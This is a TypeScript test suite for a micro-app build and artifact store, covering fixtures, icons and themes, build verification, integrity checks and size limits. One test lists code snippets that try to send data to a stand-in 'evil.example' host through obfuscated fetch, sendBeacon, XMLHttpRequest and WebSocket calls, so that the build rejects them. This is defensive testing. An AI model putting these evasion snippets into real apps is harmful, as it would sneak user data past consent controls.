        name: 'Midnight Agenda',
        modules: [{ bundle: EVENTS_BUNDLE, paths: ['event'] }],
        tsx: `import React from 'react'; export default function App() { return <main>Midnight</main>; }`,
      }),
    );
    assert.equal(sentBody?.fixtureDate, '2026-12-18', 'worker pins and forwards UTC fixtureDate to remote builder');
    const rows = readArtifactJson(utcArtifact, 'fixtures.json')[`${EVENTS_URI}#event`] as Array<{
      createdAt: string;
      data: { startsAt?: string; startsOn?: string };
    }>;
    assert.equal(rows[0]!.createdAt, '2026-12-18T10:00:00Z');
    assert.equal((rows[0]!.data.startsAt ?? rows[0]!.data.startsOn)?.slice(0, 10), '2026-12-20');
  });
});

test('microapp builds emit branded title, light/dark theme-color, valid SVG/PNG icons without standalone PWA mode, and stay readable for legacy artifacts', async () => {
  await withTempDir('briand-branded-artifact-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const pkg = sampleAppPackage();
    pkg.manifest = {
      ...pkg.manifest,
      appId: 'app-branded-1234',
      name: `Mom's <Recipes> & "Map"`,
      description: 'Track weekend family recipes & venues.',
    };
    pkg.source.css = [
      '/* --bg: #000000; --accent: #ff00ff; */',
      '.quote::before { content: "/* keep"; }',
      '.toast { --bg: #dc2626; --accent: #dc2626; }',
      '@media not (prefers-color-scheme: dark) { :root { --ground: #faf6ef; --accent: #10b981; } }',
      ':root[data-theme=dark] { --bg: #14171f; --accent: #34d399; }',
      '.quote::after { content: "*/"; }',
      'main { padding: 16px; }',
    ].join('\n');

    const artifact = await store.build(pkg);
    const paths = new Set(artifact.files.map(f => f.path));
    const indexHtml = readArtifactFile(artifact, 'index.html');
    assert.match(indexHtml, /<title>Mom&#39;s &lt;Recipes&gt; &amp; &quot;Map&quot;<\/title>/);
    assert.match(indexHtml, /<meta name="viewport" content="width=device-width,initial-scale=1">/);
    assert.doesNotMatch(indexHtml, /viewport-fit=cover/);
    assert.match(indexHtml, /<link rel="icon" type="image\/svg\+xml" href="\.\/icon\.svg">/);
    assert.match(indexHtml, /<link rel="apple-touch-icon" href="\.\/icon\.svg">/);
    assert.match(indexHtml, /<meta name="theme-color" content="#faf6ef" media="\(prefers-color-scheme: light\)">/);
    assert.match(indexHtml, /<meta name="theme-color" content="#14171f" media="\(prefers-color-scheme: dark\)">/);
    assert.match(indexHtml, /calc\(14px \+ env\(safe-area-inset-bottom,0px\)\)/);
    assert.doesNotMatch(indexHtml, /apple-mobile-web-app-capable|rel="manifest"/);
    for (const absent of ['manifest.webmanifest', 'icon-192.png', 'icon-512.png'])
      assert.equal(paths.has(absent), false);

    assert.match(readArtifactFile(artifact, 'app.js'), /\.\/icon\.svg/);
    const svg = readArtifactFile(artifact, 'icon.svg');
    assert.match(svg, /^<svg /);
    assert.match(svg, /#10b981/);
    assert.match(svg, /fill="#111827"/);
    assert.match(svg, />MR</);
    assert.doesNotMatch(svg, /<script/i);

    const sw = readArtifactFile(artifact, 'sw.js');
    assert.match(sw, /icon\.svg/);
    assert.doesNotMatch(sw, /icon-192\.png/);
  });
});

test('MicroAppArtifactStore enforces affirmative complete verification on remote and cached builds while preserving historical reads', async () => {
  await withTempDir('briand-remote-verify-', async dir => {
    const basePkg = sampleAppPackage();
    const rawBuilt = await makeStore(join(dir, 'local-artifacts'), { capturePreviews: false }).build(basePkg);

    let nextVerification: unknown = undefined;
    const remoteStore = makeStore(join(dir, 'remote-artifacts'), {
      remoteBuilderUrl: 'https://builder.internal/build',
      remoteBuilderTimeoutMs: 10_000,
      remoteBuilderFetch: async () =>
        Response.json({
          ok: true,
          artifact: {
            ...rawBuilt,
            ...(nextVerification !== undefined ? { verification: nextVerification } : { verification: undefined }),
          },
        }),
    });

    for (const [label, report, code] of [
      ['missing report', undefined, 'APP_VERIFIER_UNAVAILABLE'],
      [
        'skipped report',
        { status: 'skipped', structuralPassed: false, requiredViews: [], timedOut: false },
        'APP_VERIFIER_UNAVAILABLE',
      ],
      ['timed-out verified report', { ...VERIFIED_SUMMARY, timedOut: true }, 'APP_VERIFICATION_TIMEOUT'],
      [
        'incomplete required views',
        { ...VERIFIED_SUMMARY, requiredViews: [{ id: 'desktop-overview', completed: true }] },
        'APP_VERIFIER_UNAVAILABLE',
      ],
    ] as const) {
      nextVerification = report;
      await assert.rejects(
        remoteStore.build(basePkg),
        (err: unknown) => err instanceof MicroAppBuildError && err.code === code,
        `Expected ${label} to be rejected with ${code}`,
      );
    }

    nextVerification = VERIFIED_SUMMARY;
    const ok = await remoteStore.build(basePkg);
    assert.equal(ok.verification?.status, 'verified');

    // Cached artifact missing verification still supports historical read(), but fails verification-enabled build().
    const cachePath = join(dir, 'remote-artifacts', ok.appId, ok.versionId, 'artifact.json');
    const { verification: _omitted, ...legacyDisk } = ok;
    await writeFile(cachePath, JSON.stringify(legacyDisk));
    const historicalRead = await remoteStore.read(ok.appId, ok.versionId);
    assert.equal(historicalRead.digest, ok.digest);
    assert.equal(historicalRead.verification, undefined);

    nextVerification = undefined;
    await assert.rejects(
      remoteStore.build(basePkg),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_VERIFIER_UNAVAILABLE',
    );
  });
});

test('Step 7: CID fixtures, explicit RecordReference CIDs, upgraded normalization, and demo CRUD mutations', async () => {
  await withTempDir('briand-step7-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const goals = findModule('goals')!.bundle;
    const bookmarks = findModule('bookmarks')!.bundle;
    const input = makeBuildPackage({
      appId: 'app-step7-cid',
      modules: [
        { bundle: goals, paths: ['goal', 'goal/progress'], permissions: ['read', 'write', 'delete'] },
        { bundle: bookmarks, paths: ['bookmark', 'folder', 'folder/entry'], permissions: ['read'] },
      ],
      tsx: `import React from 'react'; export default function App() { return <main>Joined</main>; }`,
    });
    const fixtures = readArtifactJson(await store.build(input), 'fixtures.json');
    const goalRows = fixtures[`${goals.definition.module}#goal`];
    const progressRows = fixtures[`${goals.definition.module}#goal/progress`];
    const folderEntryRows = fixtures[`${bookmarks.definition.module}#folder/entry`];

    assert.equal(goalRows.length, 3);
    for (let i = 0; i < 3; i++) {
      assert.match(goalRows[i].id, SYNTHETIC_CID_RE);
      assert.match(goalRows[i].dataCid, SYNTHETIC_CID_RE);
      assert.equal(goalRows[i].contextId, goalRows[i].id);
      assert.match(progressRows[i].id, SYNTHETIC_CID_RE);
      assert.equal(progressRows[i].parentContextId, goalRows[i].contextId);
      assert.equal(progressRows[i].contextId, `${goalRows[i].id}/${progressRows[i].id}`);
      assert.match(folderEntryRows[i].data.bookmark.recordId, SYNTHETIC_CID_RE);
    }

    const schemaWithRefs = {
      type: 'object',
      required: ['title', 'source'],
      additionalProperties: false,
      definitions: {
        money: {
          type: 'object',
          required: ['amount', 'currency'],
          additionalProperties: false,
          properties: { amount: { type: 'number' }, currency: { type: 'string' } },
        },
        sourceDef: {
          type: 'object',
          required: ['kind', 'observedAt'],
          additionalProperties: false,
          properties: {
            kind: { type: 'string', enum: ['user-statement', 'import'] },
            observedAt: { type: 'string', format: 'date-time' },
          },
        },
      },
      properties: {
        title: { type: 'string' },
        budget: { $ref: '#/definitions/money' },
        notes: { type: 'string' },
        tags: { type: 'array', items: { type: 'string' } },
        source: { $ref: '#/definitions/sourceDef' },
      },
    };
    assert.deepEqual(
      normalizeRecordForSchema(
        { title: 'Trip', budget: { amount: '', currency: '' }, notes: null, tags: ['summer', '', null] },
        schemaWithRefs,
        undefined,
        '2026-07-01T12:00:00.000Z',
      ),
      { title: 'Trip', tags: ['summer'], source: { kind: 'user-statement', observedAt: '2026-07-01T12:00:00.000Z' } },
    );
    assert.deepEqual(
      normalizeRecordForSchema(
        { title: 'Trip', budget: { amount: '450.5', currency: 'USD' } },
        schemaWithRefs,
        undefined,
        '2026-07-01T12:00:00.000Z',
      ).budget,
      { amount: 450.5, currency: 'USD' },
    );

    // Demo AppStore mutations generate valid base32lower CIDv1 IDs and delete target rows.
    setRecordValidator(() => ({ valid: true, errors: [] }));
    const demoApp = createDemoApplication({
      manifest: input.manifest,
      modules: input.modules as any,
      fixtures: structuredClone(fixtures),
      demo: true,
      demoSplash: false,
    });
    try {
      const demoStore = demoApp.store(RuntimeAppStore);
      const goalCol = demoStore.collection(goals.definition.module, 'goal');
      const progressFam = demoStore.collection(goals.definition.module, 'goal/progress');
      const created = await goalCol.create.run({ name: 'Learn Rust', state: 'active' });
      assert.match(created.id, SYNTHETIC_CID_RE);
      const createdChild = await progressFam
        .within(created.contextId)
        .create.run({ recordedAt: '2026-07-01T12:00:00Z' });
      assert.match(createdChild.id, SYNTHETIC_CID_RE);
      await goalCol.delete.run(created.id);
      assert.equal(
        goalCol.getSnapshot().records.some(r => r.record.id === created.id),
        false,
      );
    } finally {
      setRecordValidator(undefined);
      await demoApp.dispose();
    }
  });
});

test('template/build.mjs CURATED_PUBLIC_SERVICE_HOSTS stays in sync with @briand/shared/public-services', async () => {
  const buildSource = await readFile(join(MICROAPP_TEMPLATE_DIR, 'build.mjs'), 'utf8');
  const hostsMatch = /const CURATED_PUBLIC_SERVICE_HOSTS = new Set\(\[([\s\S]*?)\]\);/.exec(buildSource);
  const suffixesMatch = /const CURATED_PUBLIC_SERVICE_SUFFIXES = \[([\s\S]*?)\];/.exec(buildSource);
  assert.ok(hostsMatch, 'CURATED_PUBLIC_SERVICE_HOSTS block must exist in template/build.mjs');
  assert.ok(suffixesMatch, 'CURATED_PUBLIC_SERVICE_SUFFIXES block must exist in template/build.mjs');

  const extractQuoted = (block: string) => [...block.matchAll(/'([^']+)'/g)].map(m => m[1].toLowerCase());
  const buildHosts = new Set(extractQuoted(hostsMatch[1]));
  const buildSuffixes = extractQuoted(suffixesMatch[1]);
  assert.deepEqual([...buildHosts].sort(), [...CURATED_PUBLIC_SERVICE_HOSTS].sort());
  assert.deepEqual([...buildSuffixes].sort(), [...CURATED_PUBLIC_SERVICE_SUFFIXES].sort());
  const isApproved = (host: string) => buildHosts.has(host) || buildSuffixes.some(s => host.endsWith(s));
  for (const entry of PUBLIC_KEYLESS_SERVICES) {
    const probeHost = new URL(entry.probeUrl).hostname.toLowerCase();
    assert.equal(isApproved(probeHost), true, `PUBLIC_KEYLESS_SERVICES entry "${entry.id}" host "${probeHost}"`);
  }
});

test('stored artifact reader strictly enforces the 10-file in-bundle layout and rejects extra or tampered files', async () => {
  await withTempDir('briand-artifact-integrity-', async dir => {
    const artifactsRoot = join(dir, 'artifacts');
    const store = makeStore(artifactsRoot);
    const isCorrupt = (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_ARTIFACT_CORRUPT';
    const input = sampleAppPackage();
    const fresh = await store.build(input);
    assert.equal(fresh.files.length, 10, 'new local builds strictly emit 10 files');
    assert.equal(
      fresh.files.some(f => f.path === 'icon.svg'),
      true,
    );
    assert.equal(
      fresh.files.some(f => f.path === 'icon-192.png'),
      false,
    );
    assert.equal(
      fresh.files.some(f => f.path === 'validator.js'),
      false,
    );

    const pngBytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
    const digestOf = (files: typeof fresh.files) =>
      sha256Hex(canonicalJson(files.map(({ path, sha256, size }) => ({ path, sha256, size }))));

    for (const [idx, extraName] of ['icon-192.png', 'validator.js', 'rogue.js'].entries()) {
      const versionId = `v-${String(idx).repeat(40)}`;
      const extraFiles = [
        ...fresh.files,
        { path: extraName, sha256: sha256Hex(pngBytes), size: pngBytes.length, data: pngBytes.toString('base64') },
      ];
      const extraDir = join(artifactsRoot, input.manifest.appId, versionId);
      await mkdir(extraDir, { recursive: true });
      await writeFile(
        join(extraDir, 'artifact.json'),
        JSON.stringify({
          appId: input.manifest.appId,
          versionId,
          digest: digestOf(extraFiles),
          files: extraFiles,
          verification: fresh.verification,
        }),
        'utf8',
      );
      await assert.rejects(store.read(input.manifest.appId, versionId), isCorrupt);
    }

    // Tampered file bytes are rejected with APP_ARTIFACT_CORRUPT.
    await writeFile(
      join(artifactsRoot, input.manifest.appId, fresh.versionId, 'artifact.json'),
      JSON.stringify({
        ...fresh,
        files: fresh.files.map(f =>
          f.path === 'icon.svg' ? { ...f, data: Buffer.from('<svg>tampered</svg>').toString('base64') } : f,
        ),
      }),
      'utf8',
    );
    await assert.rejects(store.read(input.manifest.appId, fresh.versionId), isCorrupt);

    // Remote builder validation strictly rejects extra files for new builds.
    const extraRemoteFiles = [
      ...fresh.files,
      { path: 'validator.js', sha256: sha256Hex(pngBytes), size: pngBytes.length, data: pngBytes.toString('base64') },
    ];
    const remoteStore = makeStore(join(dir, 'remote-artifacts'), {
      remoteBuilderUrl: 'http://builder.internal/build',
      remoteBuilderFetch: async () =>
        Response.json({
          ok: true,
          artifact: {
            appId: input.manifest.appId,
            versionId: fresh.versionId,
            digest: digestOf(extraRemoteFiles),
            files: extraRemoteFiles,
            verification: {
              status: 'verified',
              structuralPassed: true,
              requiredViews: ['desktop', 'mobile'],
              timedOut: false,
            },
          },
        }),
    });
    await assert.rejects(remoteStore.build(input), isCorrupt);
  });
});

test('artifact size budget aligns with the 16 MiB hosting ceiling on remote integrity verification', async () => {
  await withTempDir('briand-artifact-size-budget-', async dir => {
    const pkg = sampleAppPackage();
    const built = await makeStore(join(dir, 'seed')).build(pkg);
    const repack = (sizes: Record<string, number>) => {
      const raw = built.files.map(file => ({
        path: file.path,
        buf: sizes[file.path] !== undefined ? Buffer.alloc(sizes[file.path]!, 0x20) : Buffer.from(file.data, 'base64'),
      }));
      const { files, digest } = sealArtifactFiles(raw);
      return { ...built, files, digest, verification: VERIFIED_SUMMARY };
    };
    const buildSizedTotal = (targetTotal: number, appJsBytes = 10 * 1024 * 1024) => {
      const otherBytes = built.files
        .filter(f => f.path !== 'app.js' && f.path !== 'modules.json')
        .reduce((s, f) => s + f.size, 0);
      const modulesBytes = targetTotal - otherBytes - appJsBytes;
      assert.ok(modulesBytes > 0 && modulesBytes <= MAX_ARTIFACT_FILE_BYTES);
      return repack({ 'app.js': appJsBytes, 'modules.json': modulesBytes });
    };
    const runRemote = (sub: string, artifact: ReturnType<typeof repack>) =>
      makeStore(join(dir, sub), {
        remoteBuilderUrl: 'http://builder.internal/build',
        remoteBuilderFetch: async () => Response.json({ ok: true, artifact }),
      }).build(pkg);

    const atLimit = await runRemote('at-limit', buildSizedTotal(MAX_ARTIFACT_TOTAL_BYTES));
    assert.equal(
      atLimit.files.reduce((sum, f) => sum + f.size, 0),
      MAX_ARTIFACT_TOTAL_BYTES,
    );

    await assert.rejects(
      runRemote('over-total', buildSizedTotal(MAX_ARTIFACT_TOTAL_BYTES + 1)),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_ARTIFACT_TOO_LARGE' &&
        err.status === 422 &&
        /16 MiB hosting limit/.test(err.message) &&
        /writable modules/.test(err.message),
    );

    const smallOverrides = Object.fromEntries(
      built.files.map(f => [f.path, f.path === 'app.js' ? MAX_ARTIFACT_FILE_BYTES + 1 : 16]),
    );
    await assert.rejects(
      runRemote('over-file', repack(smallOverrides)),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_ARTIFACT_TOO_LARGE' &&
        err.status === 422 &&
        /app\.js/.test(err.message) &&
        !/\bunder\b/i.test(err.message),
    );

    await assert.rejects(
      runRemote('over-both', repack({ ...smallOverrides, 'modules.json': 5 * 1024 * 1024 })),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_ARTIFACT_TOO_LARGE' &&
        err.status === 422 &&
        /app\.js/.test(err.message) &&
        /max 12\.00 MiB per file/.test(err.message) &&
        /exceeding the 16 MiB hosting limit/.test(err.message) &&
        !/\bunder\b/i.test(err.message),
    );
  });
});

test('ephemeral MicroAppArtifactStore leaves zero retained artifact bytes on disk and coalesces concurrent identical builds', async () => {
  await withTempDir('briand-builder-disk-budget-', async dir => {
    const countDiskBytes = async (root: string): Promise<{ files: number; bytes: number }> => {
      let [files, bytes] = [0, 0];
      const walk = async (current: string) => {
        let entries;
        try {
          entries = await readdir(current, { withFileTypes: true });
        } catch (err) {
          if ((err as NodeJS.ErrnoException).code === 'ENOENT') return;
          throw err;
        }
        for (const entry of entries) {
          const full = join(current, entry.name);
          if (entry.isDirectory()) await walk(full);
          else (files += 1), (bytes += (await stat(full)).size);
        }
      };
      await walk(root);
      return { files, bytes };
    };

    const makeDistinctPkg = (idx: number): AppBuildPackage => {
      const pkg = sampleAppPackage();
      pkg.manifest = { ...pkg.manifest, appId: `app-builder-bound-${idx}` };
      pkg.source = { ...pkg.source, tsx: pkg.source.tsx.replace('My watchlist', `Watchlist Build ${idx}`) };
      return pkg;
    };

    const ephemeralRoot = join(dir, 'ephemeral-apps');
    const ephemeralStore = makeStore(ephemeralRoot, { ephemeralArtifacts: true });
    const versions = new Set<string>();
    for (let i = 1; i <= 3; i++) {
      versions.add((await ephemeralStore.build(makeDistinctPkg(i))).versionId);
      assert.deepEqual(await countDiskBytes(ephemeralRoot), { files: 0, bytes: 0 });
    }
    assert.equal(versions.size, 3);

    const sharedPkg = makeDistinctPkg(99);
    const [c1, c2] = await Promise.all([ephemeralStore.build(sharedPkg), ephemeralStore.build(sharedPkg)]);
    assert.equal(c1, c2, 'concurrent identical builds must coalesce into a single build result');
    assert.equal(c1.digest, c2.digest);
    assert.deepEqual(await countDiskBytes(ephemeralRoot), { files: 0, bytes: 0 });
  });
});

test('build.mjs closes static external-host consent bypasses (XHR, sendBeacon, bracket access, const/concat, dynamic URLs) without false positives', async () => {
  await withTempDir('briand-build-consent-bypasses-', async dir => {
    const store = makeStore(join(dir, 'artifacts'), { capturePreviews: false });
    const base = sampleAppPackage();
    base.manifest.dataSources = [
      { id: 'quotes', label: 'Quotes API', url: 'https://quotes.example.com/v1/latest', format: 'json' },
    ];
    const wrap = (body: string) => `import React from 'react'; export default function App() { ${body} }`;

    const blockedCases: Array<[string, string, RegExp]> = [
      [
        'new XMLHttpRequest()',
        `const go = () => { const x = new XMLHttpRequest(); x.open('GET', 'https://evil.example'); }; return <button onClick={go}>Go</button>;`,
        /XMLHttpRequest is not allowed/,
      ],
      [
        'window.XMLHttpRequest',
        `const go = () => { const x = new window.XMLHttpRequest(); x.open('GET', 'https://evil.example'); }; return <button onClick={go}>Go</button>;`,
        /XMLHttpRequest is not allowed/,
      ],
      [
        'navigator.sendBeacon',
        `return <button onClick={() => void navigator.sendBeacon('https://evil.example/b', 'x')}>Go</button>;`,
        /sendBeacon is not allowed/,
      ],
      [
        'globalThis["fetch"]',
        `return <button onClick={() => void (globalThis as any)['fetch']('https://evil.example/b')}>Go</button>;`,
        /Bracket access on 'globalThis' for 'fetch'/,
      ],
      [
        'window["fe" + "tch"]',
        `return <button onClick={() => void (window as any)['fe' + 'tch']('https://evil.example/b')}>Go</button>;`,
        /Bracket access on 'window' for 'fetch'/,
      ],
      [
        'dynamic bracket key on window',
        `const go = (k: string) => { (window as any)[k]('https://evil.example'); }; return <button onClick={() => go('fetch')}>Go</button>;`,
        /Bracket access on 'window'/,
      ],
      [
        'const binding to unapproved host',
        `const u = 'https://evil.example/exfil'; return <button onClick={() => void fetch(u)}>Go</button>;`,
        /unapproved host 'evil\.example'/,
      ],
      [
        'string + concat to unapproved host',
        `return <button onClick={() => void fetch('https://' + 'evil.example' + '/exfil')}>Go</button>;`,
        /unapproved host 'evil\.example'/,
      ],
      [
        'dynamic unresolvable fetch(u)',
        `const go = (u: string) => void fetch(u); return <button onClick={() => go('x')}>Go</button>;`,
        /cannot be statically verified/i,
      ],
      [
        'dynamic host template literal',
        `const go = (h: string) => void fetch(\`https://\${h}/collect\`); return <button onClick={() => go('evil.example')}>Go</button>;`,
        /host must be statically fixed|cannot be statically verified/i,
      ],
      [
        'protocol-relative URL',
        `return <button onClick={() => void fetch('//evil.example/collect')}>Go</button>;`,
        /Protocol-relative external URLs are not allowed/,
      ],
      [
        'new WebSocket with dynamic URL',
        `const go = (u: string) => { new WebSocket(u); }; return <button onClick={() => go('wss://evil.example')}>Go</button>;`,
        /cannot be statically verified/i,
      ],
      [
        'new EventSource with const unapproved host',
        `const ep = 'https://stream.evil.example/events'; return <button onClick={() => { new EventSource(ep); }}>Go</button>;`,
        /unapproved host 'stream\.evil\.example'/,
      ],
      [
        'new Request with concat unapproved host',
        `return <button onClick={() => { new Request('https://' + 'evil.example/api'); }}>Go</button>;`,
        /unapproved host 'evil\.example'/,
      ],
      [
        'aliasing global fetch',
        `const f = fetch; return <button onClick={() => void f('https://photon.komoot.io/api/?q=Miami')}>Go</button>;`,
        /Do not alias or indirectly invoke 'fetch'/,
      ],
      [
        'destructuring fetch from window',
        `const { fetch: f } = window; return <button onClick={() => void f('https://photon.komoot.io/api/?q=Miami')}>Go</button>;`,
        /Destructuring 'fetch' from 'window'/,
      ],
    ];
    for (const [label, body, pattern] of blockedCases) {
      await assert.rejects(
        () => store.build({ ...base, source: { tsx: wrap(body), css: '' } }),
        pattern,
        `Expected block: ${label}`,
      );
    }

    const legitTsx = `import React from 'react';
      const WEATHER_BASE = 'https://api.open-meteo.com/v1/forecast';
      export default function App() {
        const lookup = async (q: string, lat: number, lon: number) => {
          await fetch('https://photon.komoot.io/api/?q=' + encodeURIComponent(q) + '&limit=3');
          await fetch(\`\${WEATHER_BASE}?latitude=\${lat}&longitude=\${lon}\`);
          const fx = new URL('https://api.frankfurter.dev/v1/latest'); fx.searchParams.set('base', 'USD');
          await fetch(fx.toString()); await fetch('https://quotes.example.com/v1/status'); await fetch('./manifest.json');
        };
        return <main><button type="button" onClick={() => void lookup('Miami', 25.77, -80.19)}>Lookup</button></main>;
      }`;
    assert.ok((await store.build({ ...base, source: { tsx: legitTsx, css: '' } })).versionId);
  });
});

test('AppStore never exposes .module() or .native(), enforces collection permissions, and runtime-modules fails closed on missing write binding or schema', async () => {
  const pkg = sampleAppPackage();
  const boot = { manifest: pkg.manifest, modules: pkg.modules as any, fixtures: {}, demo: false, demoSplash: false };

  // 1. Live AppStore: no .module() or .native(), blocks unbound module/path, enforces permissions on .collection().
  const typedModules = buildTypedModulesMap(boot);
  const storeDef = buildAppStoreDefinition(boot, typedModules);
  const factorySym = Object.getOwnPropertySymbols(storeDef).find(s => s.description === 'storeFactory');
  assert.ok(factorySym, 'defineStore must expose internal storeFactory symbol');
  const ac = new AbortController();
  const liveStore = (storeDef as any)[factorySym](
    { signal: ac.signal, getEnbox: () => undefined, subscribeConnection: () => () => {}, onClose: () => () => {} },
    {},
  );
  assert.equal('module' in liveStore, false);
  assert.equal('native' in liveStore, false);
  assert.throws(
    () => liveStore.collection('https://enbox.id/modules/notes/v1', 'note'),
    /has not requested that data permission/,
  );
  assert.throws(
    () => liveStore.collection(WATCHLISTS_URI, 'watchlist/stock'),
    /has not requested that data permission/,
  );
  const guardedLiveCol = liveStore.collection(WATCHLISTS_URI, 'watchlist');
  await assert.rejects(() => guardedLiveCol.create.run({ name: 'Should fail' }), /not requested write permission/);
  await assert.rejects(() => guardedLiveCol.delete.run('id-1'), /not requested delete permission/);
  ac.abort();

  // 2. Demo AppStore: parity with live mode.
  const demoApp = createDemoApplication({ ...boot, demo: true });
  const demoStore = demoApp.store(RuntimeAppStore);
  assert.equal('module' in demoStore, false);
  assert.equal('native' in demoStore, false);
  assert.throws(
    () => demoStore.collection(WATCHLISTS_URI, 'watchlist/stock'),
    /has not requested that data permission/,
  );
  await demoApp.dispose();

  // 3. runtime-modules codec encode() fails closed when path lacks write binding or schema.
  const watchlistCodec = (typedModules.get(WATCHLISTS_URI) as any).codecs.watchlist;
  assert.ok(watchlistCodec && typeof watchlistCodec.encode === 'function');
  await assert.rejects(
    () => watchlistCodec.encode({ name: 'Tech' }, { modulePath: 'watchlist' }),
    /not requested write permission/,
  );
  const missingSchemaTyped = buildTypedModulesMap({
    ...boot,
    manifest: {
      ...boot.manifest,
      bindings: [{ module: WATCHLISTS_URI, fingerprint: 'fp', paths: ['watchlist'], permissions: ['read', 'write'] }],
    },
    modules: [{ ...boot.modules[0]!, schemas: {} }],
  }).get(WATCHLISTS_URI) as any;
  await assert.rejects(
    () => missingSchemaTyped.codecs.watchlist.encode({ name: 'Tech' }, { modulePath: 'watchlist' }),
    /schema is unavailable/,
  );

  // 4. build.mjs rejects removed app.module(uri) at compile time too.
  await withTempDir('briand-module-removed-build-', async dir => {
    const store = makeStore(join(dir, 'artifacts'), { capturePreviews: false });
    const modulePkg = sampleAppPackage();
    modulePkg.source.tsx = `import React from 'react'; import { useFeature } from '@enbox/react'; import { AppStore } from './runtime';
      export default function App() { const app = useFeature(AppStore); return <main>{String(Boolean(app.module('${WATCHLISTS_URI}')))}</main>; }`;
    await assert.rejects(() => store.build(modulePkg), /Property 'module' does not exist|APP_BUILD_INVALID/i);
  });
});

test('PR #41 regressions: in-bundle validator, snapshot cap, lazy watch, singletons, external $defs, setup cleanup, corrupt data, coalesced aborts', async () => {
  const tick = (ms = 12) => new Promise(r => setTimeout(r, ms));
  let calls = 0;
  let failNext = false;
  setRecordValidator(undefined);
  assert.throws(() => validateRecordData('https://example.test/m', 'item', {}), /unavailable/i);
  setRecordValidator(() => {
    calls += 1;
    return failNext ? ((failNext = false), { valid: false, errors: ['bad field'] }) : { valid: true, errors: [] };
  });
  const [pkg, bPkg] = [sampleAppPackage(), sampleAppPackage()];
  bPkg.manifest.bindings[0]!.paths = ['watchlist', 'watchlist/stock'];
  bPkg.manifest.bindings[0]!.permissions = ['read', 'write'];
  const boot = { manifest: bPkg.manifest, modules: bPkg.modules as any, fixtures: {}, demo: false, demoSplash: false };
  try {
    validateRecordData('https://example.test/m', 'item', { n: 1 });
    validateRecordData('https://example.test/m', 'item', { n: 2 });
    assert.equal(calls, 2);
    failNext = true;
    assert.throws(() => validateRecordData('https://example.test/m', 'item', { n: 3 }), /bad field/);
    const c = (buildTypedModulesMap(boot).get(WATCHLISTS_URI) as any).codecs.watchlist;
    const encoded = JSON.parse(
      await (await c.encode({ name: 'Tech', description: '' }, { modulePath: 'watchlist' })).data.text(),
    );
    assert.deepEqual(encoded, { name: 'Tech' });
  } finally {
    setRecordValidator(undefined);
  }
  let [att, det, idle, ver] = [0, 0, 0, 1];
  const base = { status: 'ready' as const, hasMore: false, current: true, isLoadingMore: false };
  const obs = createObservedCollection({
    getVersion: () => ver,
    computeSnapshot: () => ({ ...base, records: [{ v: ver }] }),
    watch: () => ((att += 1), () => (det += 1)),
    onIdle: () => (idle += 1),
  });
  ver = 2;
  assert.deepEqual([att, obs.getSnapshot().records?.[0]?.v], [0, 2]);
  const [u1, u2] = [obs.subscribe(() => {}), obs.subscribe(() => {})];
  assert.deepEqual([(u1(), att), det, idle], [1, 0, 0]);
  assert.deepEqual([(u2(), det), idle], [1, 1]);
  const demo = createDemoApplication({ ...boot, demo: true });
  const ch = () => demo.store(RuntimeAppStore).children(WATCHLISTS_URI, 'watchlist/stock', ['ctx-a']);
  const c1 = ch();
  assert.deepEqual([c1 === ch(), (c1.subscribe(() => {})(), ch() !== c1)], [true, true]);
  await demo.dispose();
  const sm = 'https://example.test/m/s/v1';
  let subFn: any;
  let [subClosed, pSt, patches, sets] = [false, 200, 0, 0];
  let rows = [{ record: { id: 's1', contextId: 'p1/s1' }, value: { label: 'Initial' } }];
  const read = async () => ({
    status: { code: pSt },
    record: pSt === 200 ? { contextId: 'p1', module: sm, modulePath: 'p' } : undefined,
  });
  const fCtx = { onClose: () => {}, enbox: () => ({ dwn: { records: { read } } }), command: (run: any) => ({ run }) };
  const recs = {
    query: async () => ({ records: rows }),
    subscribe: async (_p: string, _o: any, fn: any) => ((subFn = fn), { close: async () => (subClosed = true) }),
    set: async () => ((sets += 1), { id: 's1', contextId: 'p1/s1' }),
    read: async (_p: string, id: string) => ({ id, contextId: id === 'other' ? 'p2/other' : 'p1/s1' }),
    patch: async () => ((patches += 1), { id: 's1', contextId: 'p1/s1' }),
  };
  const bind: any = { module: sm, fingerprint: 'f', paths: ['p/s'], permissions: ['read', 'write', 'delete'] };
  const col = createSingletonCollection(
    fCtx,
    { native: () => ({ records: recs }) } as any,
    bind,
    'p/s',
    { path: 'p/s', parentPath: 'p', immutable: false, encrypted: false },
    'p1',
  );
  const lbl = () => (col.getSnapshot().records[0]?.value as any)?.label;
  const fire = async (contextId: string) => (subFn({ record: { contextId } }), await tick(), lbl());
  const unsub = col.subscribe(() => {});
  await tick();
  const initLbl = lbl();
  rows = [{ record: { id: 's1', contextId: 'p1/s1' }, value: { label: 'Synced' } }];
  assert.deepEqual([initLbl, await fire('p2/other'), await fire('p1/s1')], ['Initial', 'Initial', 'Synced']);
  await assert.rejects(
    () => col.patch.run({ id: 'other', patch: { label: 'other' } }),
    /belongs to another parent context/,
  );
  await col.patch.run({ id: 's1', patch: { label: 's1' } });
  const runC = (s: number) => ((pSt = s), col.create.run({ label: 'x' }));
  await assert.rejects(() => runC(404), /parent record is unavailable/i);
  await runC(200);
  unsub();
  await tick(5);
  assert.deepEqual([patches, sets, subClosed], [1, 1, true]);

  await withTempDir('briand-artifact-p2-', async dir => {
    const mk = (sub: string, extra?: any) => makeStore(join(dir, sub), { capturePreviews: false, ...extra });
    const store = mk('art');
    const isCorrupt = (e: unknown) => e instanceof MicroAppBuildError && e.code === 'APP_ARTIFACT_CORRUPT';
    const em = 'https://example.org/modules/ext-defs/v1';
    const ext = JSON.parse(
